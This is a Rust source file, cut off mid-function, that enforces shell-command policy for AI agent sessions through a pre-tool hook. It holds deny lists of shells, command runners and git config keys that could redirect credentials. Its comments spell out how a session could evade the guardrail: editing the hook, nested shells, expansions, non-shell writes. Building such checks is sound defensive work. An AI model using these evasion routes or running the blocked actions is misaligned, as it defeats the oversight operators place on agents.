//! Project agent-policy enforcement (WI-1243).
//!
//! A session carries the part of its project's policy the engine can check
//! ([`SessionPolicy`]): text that must never be written, and the rule that a
//! merge into a protected branch is a production deploy. The session's
//! PreToolUse hook posts each shell command to `POST
//! /api/agent-auth/policy-check`, which calls [`check`] and refuses the
//! command when it returns a reason.
//!
//! This is a guardrail, not a boundary. The session runs as the same user
//! that owns the hook, so it can edit the hook or its own settings, run a
//! script file, or write files with a non-shell tool; and `gh api` is not
//! read.
//!
//! The check looks at the command as a shell would run it. A line joined by
//! `&&`, `||`, `;`, `&`, `|` or `|&`, or split over newlines, is several
//! commands, and so are the bodies of `( … )` subshells, `{ …; }` groups,
//! `if`/`for`/`while` bodies and `$(…)`, backtick and `<(…)` substitutions;
//! any one of them refusing refuses the whole line. Comments and quoted
//! heredoc bodies are not commands. Assignments, reserved words (`!`,
//! `time`, `then`, `do`, …) and the `env` (with `-u NAME`), `sudo`,
//! `command`, `exec`, `nohup`, `nice` and `timeout` wrappers in front of a
//! command are stepped over, and so are git's global options,
//! so `sudo git commit` and `git -C ../other commit` are judged as the commit
//! they are. The program is matched by its basename, so `/usr/bin/git` is
//! `git`. The forbidden-text rule reads the whole line only when the line
//! contains a write verb (`git commit|push|merge|tag`, `gh pr
//! create|edit|merge`), which a `bash -c "git commit -m …"` still contains
//! as text; a read such as `git log --grep` is never refused by it.
//!
//! Two rules read the session's workspace (WI-1326). The discard guard
//! refuses a git command or `rm` that would throw
//! away a path in `discard_baseline` — the paths in the session's own tree
//! that were already dirty when it started; `reset --hard`, `clean`, `stash`
//! and a command whose paths cannot be read (a glob, an expansion, `xargs`,
//! `eval`, a `cd` earlier on the line) count as reaching every one. An `rm`
//! is judged by each path it deletes, canonicalised, not by the directory it
//! was typed in. A fresh worktree has an empty baseline, so the guard is a
//! no-op there. A session with no workspace block is settled at its first
//! check ([`settle`], WI-4056): a baseline from its cwd's repo, or, outside
//! every repo, each repo's uncommitted changes at the time the command runs. The protected-checkout rule holds only a `worktree` session:
//! it refuses a git write whose repo is a registered project checkout other
//! than the session's own worktree, and a write whose repo the line hides
//! (`GIT_DIR`, `--git-dir`, an unfollowed `cd`). Repos are resolved by `git
//! rev-parse --show-toplevel`; a lookup that fails is the session's own repo
//! for the first rule and not protected for the second.
//!
//! What this reading cannot parse with certainty fails closed rather than
//! open: an alias or function definition, a `case`, `env -C`/`-S`, an
//! unbalanced quote or paren, or nesting past its bounds. When such a part
//! names git, rm or another deleting verb, the discard guard counts it as
//! reaching every baseline path, and when the line names a git write the
//! protected-checkout rule refuses it. A program that is a variable, a
//! command substitution or a brace expansion, a shell fed its script on
//! stdin or `<(…)`, and a git subcommand that may be an alias reach every
//! baseline path whatever the line names (WI-4001); only `eval "$(ssh-agent
//! -s)"` is read as safe. With an empty baseline neither rule applies, so a
//! fresh clone is never refused for its shape.

use std::io::Read;
use std::path::{Path, PathBuf};
use std::time::{Duration, Instant};

use regex::Regex;
use vogt_engine_contract::{PermissionPosture, SessionPolicy};

mod env_dump;

/// `Some(reason)` when `command` would print the session's environment or a
/// credential-named variable (WI-4046). Applies to every session, with or
/// without a project policy; [`check`] also runs it.
pub fn check_environment(command: &str) -> Option<String> {
    env_dump::check(command)
}

/// How much of a `git commit -F` message file is read. A commit message past
/// this is not one a person typed; refusing to read the rest bounds what a
/// hostile path can make the engine do.
const MESSAGE_FILE_LIMIT: u64 = 64 * 1024;

/// How long the branch lookup waits. A `git` that does not return is treated
/// as an unknown branch rather than allowed to stall the check.
const BRANCH_LOOKUP_TIMEOUT: Duration = Duration::from_secs(2);

/// `Some(reason)` when `command`, run from `cwd`, breaks `policy`.
///
/// The reason names the rule and the pattern or the branch. It never repeats
/// the command or the text that matched: a forbidden pattern exists to keep a
/// secret out of a commit, and an error that quoted the match would put it in
/// the log instead.
///
/// A pattern that does not compile is skipped, never a blanket refusal: the
/// core already rejects a pattern it knows the engine cannot compile, and one
/// that still fails here must not turn every command into a denial.
pub fn check(policy: &SessionPolicy, command: &str, cwd: &Path) -> Option<String> {
    check_with_posture(policy, command, cwd, PermissionPosture::Standard)
}

/// [`check`] under a lane permission posture (WI-5755). `Relaxed` skips the
/// heuristic live-changes discard guard and the protected-checkout rule; every
/// other rule (environment, forbidden text, prod-deploy gate, worker branch
/// allowlist, explicit discard baseline) holds in every posture.
pub fn check_with_posture(
    policy: &SessionPolicy,
    command: &str,
    cwd: &Path,
    posture: PermissionPosture,
) -> Option<String> {
    // Every session, whatever its project policy says: its environment holds
    // its own credentials (WI-4046).
    if let Some(reason) = env_dump::check(command) {
        return Some(reason);
    }
    if line_writes(command) {
        for pattern in &policy.forbidden_text {
            let Ok(re) = Regex::new(pattern) else {
                tracing::warn!(
                    pattern,
                    "project policy pattern does not compile; skipping it"
                );
                continue;
            };
            if let Some(reason) = forbidden(&re, pattern, command, cwd) {
                return Some(reason);
            }
        }
    }
    if policy.merge_deploys_prod {
        let mains = mains(policy);
        for simple in split_commands(command) {
            if let Some(reason) = deploy(&simple, cwd, &mains) {
                return Some(reason);
            }
        }
    }
    // A worker on a work item pushes only its own branch and, when the
    // project lands by push, opens no pull request (WI-1327). Anything else
    // (an oversight session, a session with no work item) is not judged here.
    // WI-5019 (operator decision after batch 248): a worker push is a strict
    // allowlist, judged before any parsing. An allowed push skips the rest of
    // the worker rule; a refusal ends the check.
    let mut allowed_push = false;
    if policy.session_role.as_deref() == Some("worker") {
        if let Some(pattern) = policy.branch_pattern.as_deref() {
            match worker_gate(policy, pattern, command) {
                Gate::Refuse(reason) => return Some(reason),
                Gate::Allow => allowed_push = true,
                Gate::Continue => {}
            }
        }
    }
    if policy.session_role.as_deref() == Some("worker") {
        if let Some(pattern) = policy.branch_pattern.as_deref().filter(|_| !allowed_push) {
            // A git line may not name a variable or the home directory that
            // decides where git reads its configuration or which repository it
            // opens: `HOME=… git push` reads another user's config (WI-1327).
            let git_line_present = command
                .split(|c: char| c.is_whitespace() || ";&|()".contains(c))
                .any(|token| base(token) == "git");
            if git_line_present
                && worker_commands(command)
                    .iter()
                    .any(|simple| simple.split_whitespace().any(assigns_source))
            {
                return Some(
                    "refusing: a worker may not change where git reads its configuration from"
                        .to_string(),
                );
            }
            if let Some(why) = shell_rewrites_git(command, git_line_present) {
                return Some(format!(
                    "refusing: a worker git line must be plain words the shell does not rewrite ({why})"
                ));
            }
            // `cd <dir> && git push` runs git in <dir> (WI-4861): track the
            // directory the commands run in, starting from the session's cwd.
            let mut here = cwd.to_path_buf();
            for top in split_commands(command) {
                let words = command_words(&top);
                if words.first().map(|w| base(w)) == Some("cd") {
                    here = match words.get(1).filter(|_| words.len() == 2) {
                        Some(dir) => resolve_dir(dir, &here),
                        // `cd`, `cd -` or extra words: not a place we can name.
                        None => here.join("\0unresolved"),
                    };
                    continue;
                }
                for simple in worker_commands(&top) {
                    // `pushd`/`popd`, and a `cd` inside a nested shell string
                    // (`bash -c 'cd x && …'`, `eval`), move git somewhere this
                    // check does not follow: no directory is known after it.
                    if matches!(
                        command_words(&simple).first().map(|w| base(w)),
                        Some("cd" | "pushd" | "popd")
                    ) {
                        here = here.join("\0unresolved");
                        continue;
                    }
                    // `env -C <dir> git …` / `env --chdir`: git runs in a
                    // directory the line names only to the wrapper, so this
                    // command has no known directory (an explicit own-branch
                    // refspec still needs none).
                    let dir = if command_words_ext(&simple).1 {
                        here.join("\0unresolved")
                    } else {
                        here.clone()
                    };
                    if let Some(reason) = worker_branch(policy, pattern, &simple, &dir) {
                        return Some(reason);
                    }
                }
            }
        }
    }
    let relaxed = posture == PermissionPosture::Relaxed;
    let worktree = !relaxed && policy.workspace_kind.as_deref() == Some("worktree");
    let live = !relaxed && policy.discard_live_changes && policy.discard_baseline.is_empty();
    if policy.discard_baseline.is_empty()
        && !live
        && !(worktree && !policy.protected_checkouts.is_empty())
    {
        return None;
    }
    let calls = git_calls(command, cwd);
    let mut repos = Repos::default();
    if !policy.discard_baseline.is_empty() {
        if let Some(reason) = discard(policy, &calls, &mut repos) {
            return Some(reason);
        }
    } else if live {
        if let Some(reason) = discard_live(&calls, cwd, &mut repos) {
            return Some(reason);
        }
    }
    if worktree && !policy.protected_checkouts.is_empty() {
        if let Some(reason) = protected(policy, &calls, &mut repos) {
            return Some(reason);
        }
    }
    None
}

/// Whether the line contains a write. Each simple command, and each quoted
/// word re-split (`bash -c "git commit -m x"`), is read the same way the
/// deploy check reads it: wrappers off, then git's global options and gh's
/// skipped, so `git -C . commit` and `gh -R o/r pr create` are writes.
fn line_writes(command: &str) -> bool {
    split_commands(command).iter().any(|simple| {
        let words = command_words(simple);
        writes(&words)
            || words.iter().any(|word| {
                split_commands(word)
                    .iter()
                    .any(|inner| writes(&command_words(inner)))
            })
    })
}

fn writes(words: &[String]) -> bool {
    match words.first().map(|w| base(w)) {
        Some("git") => matches!(
            git_subcommand(words).as_deref(),
            Some("commit" | "push" | "merge" | "tag")
        ),
        Some("gh") => matches!(gh_pr(words), Some("create" | "edit" | "merge")),
        _ => false,
    }
}

/// The branches a deploy rule protects: the ones named, or `main` when the
/// project names none.
fn mains(policy: &SessionPolicy) -> Vec<&str> {
    if policy.main_branches.is_empty() {
        vec!["main"]
    } else {
        policy.main_branches.iter().map(String::as_str).collect()
    }
}

fn forbidden(re: &Regex, pattern: &str, command: &str, cwd: &Path) -> Option<String> {
    let hit = format!("refusing: matches forbidden pattern /{pattern}/");
    if re.is_match(command) {
        return Some(hit);
    }
    for simple in split_commands(command) {
        let words = command_words(&simple);
        if let Some(file) = commit_message_file(&words) {
            if file_matches(re, &file, &git_dir(&words, cwd)) {
                return Some(hit);
            }
        }
        if pushes_or_opens(&words) {
            if let Some(branch) = current_branch(&git_dir(&words, cwd)) {
                if re.is_match(&branch) {
                    return Some(hit);
                }
            }
        }
    }
    None
}

/// Whether the command is a `git push` or a `gh pr create`: the two that
/// publish the current branch's name without it appearing in the command.
fn pushes_or_opens(words: &[String]) -> bool {
    match (
        words.first().map(|w| base(w)),
        git_subcommand(words).as_deref(),
    ) {
        (Some("git"), Some("push")) => true,
        (Some("gh"), _) => gh_pr(words) == Some("create"),
        _ => false,
    }
}

fn deploy(simple: &str, cwd: &Path, mains: &[&str]) -> Option<String> {
    let words = command_words(simple);
    match words.first().map(|w| base(w)) {
        Some("git") => match git_subcommand(&words).as_deref() {
            Some("push") => push_deploys(&words, cwd, mains),
            _ => None,
        },
        Some("gh") => match gh_pr(&words) {
            Some("merge") => {
                Some("refusing: merging a pull request deploys to production".to_string())
            }
            _ => None,
        },
        _ => None,
    }
}

/// A `git push` deploys when it names a protected branch as a destination, or
/// when it names no ref at all and the branch it would push (the current one)
/// is protected. `HEAD` and `@` are the current branch.
fn push_deploys(words: &[String], cwd: &Path, mains: &[&str]) -> Option<String> {
    let args = git_args(words);
    let mut refs = Vec::new();
    let mut seen_remote = false;
    for arg in args.into_iter().skip(1) {
        if arg == "--" {
            continue;
        }
        if arg.starts_with('-') {
            continue;
        }
        if !seen_remote && !arg.contains(':') && !arg.starts_with('+') {
            seen_remote = true;
            continue;
        }
        refs.push(arg);
    }
    let dir = git_dir(words, cwd);
    let branch = current_branch(&dir);
    if refs.is_empty() {
        let branch = branch?;
        return is_main(&branch, mains)
            .then(|| format!("refusing: pushing {branch} deploys to production"));
    }
    refs.into_iter().find_map(|r| {
        let dest = r.split(':').next_back().unwrap_or(&r);
        let dest = dest.trim_start_matches('+');
        let dest = dest.strip_prefix("refs/heads/").unwrap_or(dest);
        // `HEAD` and `@` name no branch of their own; they are the current one.
        let dest = if dest == "HEAD" || dest == "@" {
            branch.as_deref().unwrap_or(dest)
        } else {
            dest
        };
        is_main(dest, mains).then(|| format!("refusing: pushing to {dest} deploys to production"))
    })
}

fn is_main(branch: &str, mains: &[&str]) -> bool {
    mains.contains(&branch)
}

/// Each simple command on the line, and each simple command a quoted word
/// carries (`bash -c "git push …"`), recursively, so a worker's push is
/// judged inside nested wrappers too (`bash -c "sh -c '…'"`). Nesting deeper
/// than [`WORKER_NESTING_LIMIT`] is cut off; the deepest level is still
/// judged as a plain command.
fn worker_commands(command: &str) -> Vec<String> {
    let mut out = Vec::new();
    collect_worker_commands(command, 0, &mut out);
    out
}

const WORKER_NESTING_LIMIT: usize = 8;

fn collect_worker_commands(command: &str, depth: usize, out: &mut Vec<String>) {
    for simple in split_commands(command) {
        if depth < WORKER_NESTING_LIMIT {
            if let Some(payload) = worker_wrapped(&command_words(&simple)) {
                collect_worker_commands(&payload, depth + 1, out);
            }
            for word in command_words(&simple) {
                // A word that is itself the whole simple command adds nothing.
                if word != simple {
                    collect_worker_commands(&word, depth + 1, out);
                }
            }
        }
        out.push(simple);
    }
}

/// The command a wrapper that runs another command carries: `xargs [opts]
/// cmd …`, `find … -exec|-execdir cmd … ;|+` and `eval word …`, joined back
/// into one line. `None` for any other command.
fn worker_wrapped(words: &[String]) -> Option<String> {
    match words.first().map(|w| base(w)) {
        Some("xargs") => Some(xargs_command(words).join(" ")),
        Some("eval") => Some(words[1..].join(" ")),
        Some("find") => {
            let payloads: Vec<String> = words
                .split(|w| w == "-exec" || w == "-execdir" || w == "-ok" || w == "-okdir")
                .skip(1)
                .map(|rest| {
                    rest.iter()
                        .take_while(|w| *w != ";" && *w != "\\;" && *w != "+")
                        .cloned()
                        .collect::<Vec<_>>()
                        .join(" ")
                })
                .collect();
            Some(payloads.join(" ; "))
        }
        _ => None,
    }
}

/// The worker rule for one simple command (WI-1327): a `git push` must name
/// only the worker's own branch, and a `gh pr create` is refused when the
/// project does not let a worker open one. `None` when the command is allowed.
///
/// The PR-open rule matches command text, so it is best effort: it catches
/// the common forms and honest mistakes (wrappers, nested shells, `xargs`,
/// `find -exec`, `eval`), not a determined agent. Credential-level
/// enforcement is WI-4831.
fn worker_branch(
    policy: &SessionPolicy,
    pattern: &str,
    simple: &str,
    cwd: &Path,
) -> Option<String> {
    let mut words = command_words(simple);
    let loose_push = words.first().map(|w| base(w)) == Some("git")
        && git_subcommand(&words).as_deref() == Some("push");
    // WI-5019: a push is judged on the words git receives, split exactly as
    // the shell splits them (B1), so quoted text that looks like a
    // redirection stays an argument and a real redirection is dropped. Fail
    // closed: a command that may push but whose program word or a git global
    // option is not plain text is refused.
    let refuse = |why: &str| {
        Some(format!(
            "refusing: a worker push must be plain words the shell does not expand ({why})"
        ))
    };
    let mentions_push = simple.contains("push");
    match strict_shell_words(simple) {
        Err(why) => {
            let program_plain = words
                .first()
                .is_some_and(|w| !w.contains(['$', '`', '"', '\'', '\\']) && !w.contains('\0'));
            if loose_push || (mentions_push && !program_plain) {
                return refuse(why);
            }
        }
        Ok(strict) => {
            let strict = words_assigning(strict).0;
            let program = strict.first().map(String::as_str).unwrap_or("");
            let may_push = strict.iter().any(|w| w.contains("push"));
            if program.contains('\0') && may_push {
                return refuse("the program is an expansion");
            }
            if base(program) == "git" {
                match git_global_scan(&strict, true) {
                    Err(why) if may_push => return refuse(&why),
                    Ok(at) if strict.get(at).map(String::as_str) == Some("push") => {
                        words = strict;
                    }
                    _ if loose_push => return refuse("git options it cannot read"),
                    _ => {}
                }
            } else if loose_push {
                return refuse("the program is not plain git");
            }
        }
    }
    match words.first().map(|w| base(w)) {
        Some("git") => worker_git(&words, pattern, policy, cwd),
        Some("gh") if gh_pr(&words) == Some("create") && policy.open_pr_allowed == Some(false) => {
            Some(
                "refusing: a worker does not open pull requests; it lands its branch and stops"
                    .to_string(),
            )
        }
        _ => None,
    }
}

/// A git command by a worker. A worker's git reads its configuration from
/// the repository and the user's files, and nothing on its command line may
/// change that beyond the user's identity: a `-c` or `--config-env` key other
/// than `user.*`, an explicit git directory, a config write, a mirror, or an
/// alias all can widen a push or pull in another config (WI-1327). The push
/// itself is judged by [`worker_push`].
fn worker_git(
    words: &[String],
    pattern: &str,
    policy: &SessionPolicy,
    cwd: &Path,
) -> Option<String> {
    if command_line_config(words)
        .iter()
        .any(|key| denied_config_key(key))
    {
        return Some(
            "refusing: a worker may not set this git configuration on the command line".to_string(),
        );
    }
    // `--git-dir` / `--work-tree` name the repository like `-C` does and are
    // resolved by `git_dir`; a pair that disagrees, or that is mixed with
    // `-C`, resolves to no directory, so a push that needs one is refused.
    let dir = git_dir(words, cwd);
    match git_subcommand(words).as_deref() {
        Some("push") => worker_push(words, pattern, policy, &dir),
        Some("config") => (!read_only_config(words))
            .then(|| "refusing: a worker may read git configuration but not change it".to_string()),
        Some("branch") if sets_upstream_to_landing(words, policy) => {
            Some("refusing: a worker may not make a landing branch its upstream".to_string())
        }
        Some("remote")
            if words
                .iter()
                .any(|w| w == "--mirror" || w.starts_with("--mirror=")) =>
        {
            Some("refusing: a worker may not add a mirror remote".to_string())
        }
        Some(name) => git_line(&dir, &["config", "--get", &format!("alias.{name}")])
            .is_some()
            .then(|| "refusing: a worker may not run a git alias".to_string()),
        None => None,
    }
}

/// The `-c` keys a worker may not set (lowercased): anything that changes what
/// a push sends or where, which alias, include, URL, credential, transport or
/// worktree git follows, or which program it runs for them. Other keys (colour,
/// pager, diff options) cannot widen a push, so they are allowed.
fn denied_config_key(key: &str) -> bool {
    const PREFIXES: &[&str] = &[
        "push.",
        "remote.",
        "branch.",
        "alias.",
        "include.",
        "includeif.",
        "url.",
        "credential.",
        "http.",
        "protocol.",
        "core.worktree",
        "core.hookspath",
        "core.sshcommand",
        "core.bare",
        "core.fsmonitor",
        "core.editor",
        "diff.external",
        "gpg.program",
        "filter.",
    ];
    PREFIXES.iter().any(|prefix| key.starts_with(prefix))
}

/// Whether a `git branch -u` / `--set-upstream-to` names a landing branch,
/// by its name or as `<remote>/<name>`.
fn sets_upstream_to_landing(words: &[String], policy: &SessionPolicy) -> bool {
    let mut target = None;
    let mut iter = words.iter().map(String::as_str);
    while let Some(word) = iter.next() {
        if word == "-u" || word == "--set-upstream-to" {
            target = iter.next();
        } else if let Some(rest) = word
            .strip_prefix("--set-upstream-to=")
            .or_else(|| word.strip_prefix("-u").filter(|rest| !rest.is_empty()))
        {
            target = Some(rest);
        }
    }
    target.is_some_and(|target| {
        policy
            .landing_mains
            .iter()
            .any(|main| target == main || target.ends_with(&format!("/{main}")))
    })
}

/// Whether a `git config` only reads: a read flag and no write flag, or a
/// single key with no value.
fn read_only_config(words: &[String]) -> bool {
    const WRITES: &[&str] = &[
        "--add",
        "--replace-all",
        "--unset",
        "--unset-all",
        "--remove-section",
        "--rename-section",
        "-e",
        "--edit",
    ];
    const READS: &[&str] = &[
        "--get",
        "--get-all",
        "--get-regexp",
        "--get-urlmatch",
        "--list",
        "-l",
    ];
    let args = git_args(words);
    let args = &args[1..];
    if args.iter().any(|a| WRITES.contains(&a.as_str())) {
        return false;
    }
    if args.iter().any(|a| READS.contains(&a.as_str())) {
        return true;
    }
    args.iter().filter(|a| !a.starts_with('-')).count() == 1
}

/// The keys `-c key=value`, `-ckey=value` and `--config-env[=]key=ENV` set
/// anywhere on the git command line, lowercased.
fn command_line_config(words: &[String]) -> Vec<String> {
    let mut keys = Vec::new();
    let mut iter = words.iter().map(String::as_str).skip(1);
    while let Some(word) = iter.next() {
        let setting = if word == "-c" || word == "--config-env" {
            iter.next()
        } else if let Some(rest) = word.strip_prefix("--config-env=") {
            Some(rest)
        } else {
            word.strip_prefix("-c").filter(|rest| !rest.is_empty())
        };
        if let Some(setting) = setting {
            let key = setting.split('=').next().unwrap_or(setting);
            keys.push(key.to_ascii_lowercase());
        }
    }
    keys
}

/// Whether a word assigns one of the variables that decide where git reads
/// its configuration or which repository it opens (`HOME=…`, `GIT_CONFIG_GLOBAL=…`).
/// A path that merely mentions `$HOME` is not an assignment.
fn assigns_source(word: &str) -> bool {
    let Some((name, _)) = word.split_once('=') else {
        return false;
    };
    // `NAME+=value` is an append to the variable, so it names the same one.
    let name = name.strip_suffix('+').unwrap_or(name);
    matches!(
        name,
        "HOME" | "XDG_CONFIG_HOME" | "GIT_DIR" | "GIT_COMMON_DIR" | "GIT_WORK_TREE"
    ) || name.starts_with("GIT_CONFIG")
}

/// A `git push` by a worker. Explicit refspecs must each name the worker's
/// own branch. With none, git sends the remote's configured push refspecs or,
/// failing those, the current branch; both are checked here, and so is a
/// configured mirror.
fn worker_push(
    words: &[String],
    pattern: &str,
    policy: &SessionPolicy,
    dir: &Path,
) -> Option<String> {
    // WI-5019: shell redirections (`2>&1`, `> out.log`) reach git as no
    // argument at all, so they are neither the remote nor a refspec.
    let args = git_args(words);
    let mut refs = Vec::new();
    let mut named_remote: Option<String> = None;
    let mut iter = args.iter().skip(1);
    let mut positional_only = false;
    while let Some(arg) = iter.next() {
        if !positional_only && arg == "--" {
            positional_only = true;
            continue;
        }
        if !positional_only {
            if let Some(long) = arg.strip_prefix("--") {
                let (name, inline) = match long.split_once('=') {
                    Some((name, value)) => (name, Some(value)),
                    None => (long, None),
                };
                // WI-5019 (B2): git takes any unique prefix of a long
                // option, so a prefix of a refused flag is refused, and so is
                // any flag not known here exactly.
                let prefix_of = |full: &str| !name.is_empty() && full.starts_with(name);
                if name.starts_with("force") || prefix_of("force") || prefix_of("force-with-lease")
                {
                    return Some("refusing: a worker may not force-push".to_string());
                }
                if prefix_of("delete") {
                    return Some("refusing: a worker may not delete a remote branch".to_string());
                }
                if REFUSED_PUSH_FLAGS.iter().any(|f| prefix_of(f)) {
                    return Some(format!(
                        "refusing: a worker pushes only its own branch (pattern {pattern})"
                    ));
                }
                let takes_value = matches!(
                    name,
                    "push-option" | "repo" | "receive-pack" | "exec" | "signed"
                );
                if !(takes_value || ALLOWED_PUSH_FLAGS.contains(&name))
                    || (inline.is_some() && !takes_value)
                {
                    return Some(format!(
                        "refusing: a worker push may use only the git push options it knows (--{name})"
                    ));
                }
                if name == "signed" {
                    continue;
                }
                // The remote runs this program in place of git-receive-pack.
                if matches!(name, "receive-pack" | "exec") {
                    return Some(format!(
                        "refusing: a worker may not choose the remote's receive-pack (--{name})"
                    ));
                }
                // Flags that take a value: the value is not the remote or a
                // refspec. `--repo` names the remote itself.
                if matches!(name, "push-option" | "repo" | "receive-pack" | "exec") {
                    let value = match inline {
                        Some(v) => Some(v.to_string()),
                        None => iter.next().cloned(),
                    };
                    if name == "repo" {
                        named_remote = value;
                    }
                }
                continue;
            }
            if let Some(short) = arg.strip_prefix('-').filter(|s| !s.is_empty()) {
                // A short cluster (`-uf`, `-o<value>`): `o` takes the rest of
                // the cluster, or the next word, as its value.
                for (i, c) in short.char_indices() {
                    match c {
                        'f' => return Some("refusing: a worker may not force-push".to_string()),
                        'd' => {
                            return Some(
                                "refusing: a worker may not delete a remote branch".to_string(),
                            )
                        }
                        'o' => {
                            if short[i + 1..].is_empty() {
                                iter.next();
                            }
                            break;
                        }
                        'u' | 'n' | 'q' | 'v' | '4' | '6' => {}
                        _ => {
                            return Some(format!(
                                "refusing: a worker push may use only the git push options it knows (-{c})"
                            ))
                        }
                    }
                }
                continue;
            }
        }
        if named_remote.is_none() && refs.is_empty() && !arg.contains(':') && !arg.starts_with('+')
        {
            named_remote = Some(arg.clone());
            continue;
        }
        refs.push(arg.clone());
    }
    let current = current_branch(dir);
    let remote = push_remote(dir, current.as_deref(), named_remote.as_deref());
    if let Some(remote) = &remote {
        if config_mirror(dir, remote) {
            return Some(
                "refusing: a worker may not push a mirror (remote.*.mirror is set)".to_string(),
            );
        }
    }
    if !refs.is_empty() {
        return refs
            .iter()
            .find_map(|r| worker_refspec(r, current.as_deref(), pattern, policy));
    }
    if let Some(remote) = &remote {
        let key = format!("remote.{remote}.push");
        let configured = git_lines(dir, &["config", "--get-all", &key]);
        if !configured.is_empty() {
            return configured
                .iter()
                .find_map(|r| worker_refspec(r, current.as_deref(), pattern, policy));
        }
    }
    let mode = git_line(dir, &["config", "--get", "push.default"]);
    match (mode.as_deref().unwrap_or("simple"), current) {
        ("matching", _) => Some(
            "refusing: a worker may not push with push.default=matching, which pushes every matching branch"
                .to_string(),
        ),
        ("nothing", _) => None,
        (_, None) => Some(format!(
            "refusing: a worker pushes only its own branch (pattern {pattern}), and the current branch is unknown"
        )),
        ("upstream" | "tracking", Some(branch)) => match upstream_branch(dir, &branch) {
            Some(target) => worker_ref(&target, pattern, policy),
            None => Some(
                "refusing: push.default=upstream and this branch has no upstream to check"
                    .to_string(),
            ),
        },
        ("simple", Some(branch)) => match upstream_branch(dir, &branch) {
            Some(target) if target != branch => Some(
                "refusing: push.default=simple would send this branch to a different branch name"
                    .to_string(),
            ),
            _ => worker_ref(&branch, pattern, policy),
        },
        (_, Some(branch)) => worker_ref(&branch, pattern, policy),
    }
}

/// Long `git push` flags that widen a push past one branch: a worker may not
/// pass them or any abbreviation of them (WI-5019).
const REFUSED_PUSH_FLAGS: &[&str] = &["mirror", "all", "branches", "tags", "prune"];

/// Long `git push` flags, without a value, a worker may pass. Spelled out in
/// full: an abbreviation is refused (WI-5019).
const ALLOWED_PUSH_FLAGS: &[&str] = &[
    "set-upstream",
    "dry-run",
    "porcelain",
    "quiet",
    "verbose",
    "progress",
    "no-progress",
    "thin",
    "no-thin",
    "verify",
    "no-verify",
    "atomic",
    "no-atomic",
    "no-signed",
    "ipv4",
    "ipv6",
];

/// What the worker allowlist gate decides about a whole command line.
enum Gate {
    /// Exactly an allowed push of the worker's own branch.
    Allow,
    Refuse(String),
    /// Not a push and builds none: the rest of the worker rule judges it.
    Continue,
}

/// A character a plain literal word in an allowed push may hold.
fn plain_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || "._/-".contains(c)
}

/// WI-5019 (operator decision 2026-11-30): a worker push is allowed only
/// as exactly `git [-C <path>] push [-u|--set-upstream] origin <own-branch>`,
/// every word a plain literal and nothing before or after it. Any other
/// line that holds `git` or `push` (with quotes and backslashes removed), or
/// a token that could build them, is refused: an expansion with git on the
/// line or in a program position, an alias, eval, source or `.`, xargs,
/// parallel, find -exec, or a shell given `-c`. No shell is emulated.
fn worker_gate(policy: &SessionPolicy, pattern: &str, command: &str) -> Gate {
    let refuse = |why: &str| Gate::Refuse(format!("refusing: {why} (WI-5019 worker allowlist)"));
    let line = command.trim_matches([' ', '\t']);
    if line.chars().all(|c| plain_char(c) || c == ' ' || c == '\t') {
        let words: Vec<&str> = line.split([' ', '\t']).filter(|w| !w.is_empty()).collect();
        let rest = match words.as_slice() {
            ["git", "push", rest @ ..] => Some(rest),
            ["git", "-C", dir, "push", rest @ ..] if !dir.starts_with('-') => Some(rest),
            _ => None,
        };
        let branch = rest.and_then(|rest| match rest {
            ["origin", branch] | ["-u" | "--set-upstream", "origin", branch] => Some(*branch),
            _ => None,
        });
        if let Some(branch) = branch.filter(|b| !b.starts_with('-')) {
            return match worker_ref(branch, pattern, policy) {
                Some(reason) => Gate::Refuse(reason),
                None => Gate::Allow,
            };
        }
    }
    let unquoted: String = command
        .chars()
        .filter(|c| !matches!(c, '\'' | '"' | '\\'))
        .collect();
    // WI-5755: the substring alone is not a push. A line that never names
    // git and holds nothing that could build it (an expansion, a glob, a brace
    // list) is no push, so `cat push-notes.md` or `ls pushd_dir` is not refused.
    let could_build_git = unquoted.contains("git")
        || unquoted.contains(['$', '`', '*', '?', '[', '{', '<', '>'])
        || unquoted.contains("eval");
    if unquoted.contains("push") && could_build_git {
        return refuse(
            "a worker push must be exactly `git [-C <path>] push [-u|--set-upstream] origin <own-branch>` in plain words",
        );
    }
    let has_git = unquoted.contains("git");
    if has_git && !command.contains("git") {
        return refuse("a worker may not spell git with quotes or escapes");
    }
    let expands = command.contains(['$', '`']);
    if has_git && expands {
        return refuse("a worker line that runs git may not hold an expansion");
    }
    const RUNNERS: &[&str] = &[
        "eval", "source", ".", "alias", "xargs", "parallel", "-exec", "-execdir", "-ok", "-okdir",
    ];
    const SHELLS: &[&str] = &[
        "sh", "bash", "zsh", "dash", "ksh", "mksh", "oksh", "fish", "ash", "busybox", "csh",
        "tcsh", "yash", "posh", "rbash",
    ];
    if command.contains("<(") || command.contains(">(") {
        return refuse("a worker may not use process substitution");
    }
    // Round 8: judge canonical words, fail closed. Quotes, escapes and
    // `$'…'` are removed from the whole line and it is split at blanks,
    // redirection and control characters, so a shell name hidden inside
    // quotes, behind a redirection or behind ANY wrapper (setsid, su -c,
    // ssh host, …) is still a word of its own. A shell basename anywhere on
    // the line refuses it; so does a glob that could match one and a brace
    // expansion.
    if command.contains("$'") || command.contains("$\"") {
        return refuse("a worker may not use $'…' or $\"…\" quoting");
    }
    if has_brace_expansion(command) {
        return refuse("a worker may not use brace expansion");
    }
    let canonical: String = command
        .chars()
        .filter(|c| !matches!(c, '\'' | '"' | '\\'))
        .collect();
    for word in canonical
        .split(|c: char| c.is_whitespace() || ";&|(){}<>".contains(c))
        .filter(|w| !w.is_empty())
    {
        let name = base(word);
        if SHELLS.contains(&name) || SHELLS.iter().any(|sh| glob_may_match(name, sh)) {
            return refuse("a worker may not run a shell");
        }
    }
    for simple in command.split(|c: char| ";&|(){}\n".contains(c)) {
        let words: Vec<&str> = simple.split_whitespace().collect();
        if words
            .iter()
            .any(|w| RUNNERS.contains(&w.trim_matches(['\'', '"'])))
        {
            return refuse(
                "a worker may not run eval, source, an alias, xargs, parallel or find -exec",
            );
        }
        if words.iter().any(|w| SHELLS.contains(&base(w)))
            && words
                .iter()
                .any(|w| w.starts_with('-') && !w.starts_with("--") && w.contains('c'))
        {
            return refuse("a worker may not run a shell with -c");
        }
        let program = words
            .iter()
            .find(|w| !is_assignment(w) && !matches!(**w, "!" | "then" | "do" | "else" | "time"));
        if program.is_some_and(|w| w.contains(['$', '`'])) {
            return refuse("a worker may not run a program named by an expansion");
        }
    }
    Gate::Continue
}

/// WI-5019 round 8: a `{…}` holding `,` or `..`, which the shell expands.
fn has_brace_expansion(command: &str) -> bool {
    let mut rest = command;
    while let Some(open) = rest.find('{') {
